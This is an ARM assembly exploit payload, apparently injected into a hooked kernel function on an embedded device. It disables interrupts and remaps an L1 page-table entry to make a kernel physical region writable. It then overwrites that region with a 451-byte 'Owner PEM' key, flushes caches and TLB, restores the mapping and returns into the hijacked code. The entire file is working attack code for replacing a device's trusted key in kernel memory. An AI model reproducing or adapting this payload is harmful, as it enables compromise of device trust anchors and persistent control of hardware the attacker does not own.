/* T-433 swap payload (ARM state). One copy per invocation (R40 then R60).
 * REQ (32B) at HDR_VA 0x40E4EAC8 (OBJ0 front gap): [0]=magic, [4]=PA,
 * [8]=expected L1 word, [12]=451. Owner PEM (451B) split: part1 (256B) at
 * PLACE 0x40E4E900, part2 (195B) at OUT spare 0x40E4EB40. OUT 0x40E4EB00: +0x24 status, +0x28 CPSR,
 * +0x30 slot, +0x34 original, +0x38 MVA.
 * Touches r0-r3 only (ir OUT, lr scratch). Tail-call 0x4005B8C4.
 * No BL (the proven payloads avoid it: relocatable .o extraction breaks
 * link relocations) — maintenance is inlined.
 */
    .text
    .arch armv7-a
    .syntax unified
read_start:
    ldr ip, =0x40E4EB00
    str r0, [ip, #0x18]
    str r1, [ip, #0x1C]
    ldr r3, [ip, #0x20]
    add r3, r3, #1
    str r3, [ip, #0x20]
    ldr r2, =0x5A5A0001
    cmp r3, r2
    bne exit_tail_nocpsr
    mrs r3, cpsr
    str r3, [ip, #0x28]
    mrs r2, cpsr
    orr r2, r2, #0xC0
    msr cpsr, r2
    ldr r0, =0x40E4EAC8
    ldr r1, [r0]
    ldr r2, =0x53573433
    cmp r1, r2
    bne refuse_e1
    ldr r1, [r0, #4]
    ldr r3, [r0, #12]
    movw r2, #451
    cmp r3, r2
    bne refuse_e1
    /* low-12: R40 0x000 / R60 0x33E (r1=PA preserved) */
    movw r2, #0xFFF
    and r3, r1, r2
    cmp r3, #0
    beq low12_ok
    movw r3, #0x33E
    cmp r3, r2
    bne refuse_e1
low12_ok:
    /* section window + kernel span via PA (single pass) */
    lsr r2, r1, #20
    movw r3, #0x780
    cmp r2, r3
    blo refuse_e1
    movw r3, #0x7FB
    cmp r2, r3
    bhi refuse_e1
    ldr r2, =0x78400000
    cmp r1, r2
    blo refuse_e1
    /* straddle: PA+451 <= (PA&~0xFFF)+0x100000 */
    movw r2, #0xFFF
    bic r3, r1, r2
    add r3, r3, #0x100000
    movw r2, #451
    add r2, r1, r2
    cmp r2, r3
    bhi refuse_e1
    /* slot + MVA (computed once, shared by check/remap/restore) */
    ldr r2, [r0, #4]
    lsr r2, r2, #20
    lsl r2, r2, #2
    ldr r3, =0x3F004000
    add r3, r3, r2
    str r3, [ip, #0x30]
    movw r2, #0xFFF
    bic r2, r1, r2
    str r2, [ip, #0x38]
    /* L1 full-word check */
    ldr r2, [ip, #0x30]
    ldr r2, [r2]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_e2
    /* remap */
    ldr r2, [r0, #4]
    lsr r2, r2, #20
    lsl r2, r2, #20
    ldr r1, =0x15406
    orr r2, r2, r1
    ldr r1, [ip, #0x30]
    str r2, [r1]
    ldr r2, [ip, #0x38]
    ldr r3, [ip, #0x30]
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c1, 0
    /* write part1 (256B, PLACE) + part2 (195B, OUT spare) */
    ldr r1, [r0, #4]
    ldr r2, =0x40E4E900
    movw r3, #256
write1:
    ldrb r0, [r2], #1
    strb r0, [r1], #1
    subs r3, r3, #1
    bne write1
    ldr r2, =0x40E4EB40
    movw r3, #195
write2:
    ldrb r0, [r2], #1
    strb r0, [r1], #1
    subs r3, r3, #1
    bne write2
    /* PoC clean */
    ldr r1, [r0, #4]
    movw r3, #0xFFF
    and r2, r1, r3
    cmp r2, #0
    beq clean_r40
    bic r1, r1, r3
    add r1, r1, #0x300
    mov r3, #9
    b clean_loop
clean_r40:
    mov r3, #8
clean_loop:
    mcr p15, 0, r1, c7, c14, 1
    add r1, r1, #64
    subs r3, r3, #1
    bne clean_loop
    mcr p15, 0, r1, c7, c10, 4
    mcr p15, 0, r1, c7, c1, 0
    /* memcmp part1 + part2 */
    ldr r1, [r0, #4]
    ldr r2, =0x40E4E900
    movw r3, #256
cmp1:
    ldrb r0, [r1], #1
    ldrb lr, [r2]
    add r2, r2, #1
    cmp r0, lr
    bne refuse_f0
    subs r3, r3, #1
    bne cmp1
    ldr r2, =0x40E4EB40
    movw r3, #195
cmp2:
    ldrb r0, [r1], #1
    ldrb lr, [r2]
    add r2, r2, #1
    cmp r0, lr
    bne refuse_f0
    subs r3, r3, #1
    bne cmp2
    /* restore + maintenance + verify (original re-read from REQ+8) */
    ldr r0, =0x40E4EAC8
    ldr r1, [ip, #0x30]
    ldr r2, [r0, #8]
    str r2, [r1]
    ldr r2, [ip, #0x38]
    ldr r3, [ip, #0x30]
    mcr p15, 0, r3, c7, c11, 1
    mcr p15, 0, r3, c7, c10, 4
    mcr p15, 0, r2, c8, c7, 1
    mcr p15, 0, r2, c7, c10, 4
    mcr p15, 0, r2, c7, c1, 0
    ldr r1, [ip, #0x30]
    ldr r2, [r1]
    ldr r1, [r0, #8]
    cmp r2, r1
    bne refuse_f1
    mov r3, #1
    str r3, [ip, #0x24]
    b exit_tail
refuse_e1: mov r3, #0xE1
    b refuse_common
refuse_e2: mov r3, #0xE2
    b refuse_common
refuse_f0: mov r3, #0xF0
    str r3, [ip, #0x24]
    b exit_tail
refuse_f1: mov r3, #0xF1
    str r3, [ip, #0x24]
refuse_common: str r3, [ip, #0x24]
    b exit_tail
exit_tail:
    ldr r3, [ip, #0x28]
    msr cpsr, r3
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
exit_tail_nocpsr:
    ldr r1, [ip, #0x1C]
    ldr r0, [ip, #0x18]
    ldr pc, =0x4005B8C4
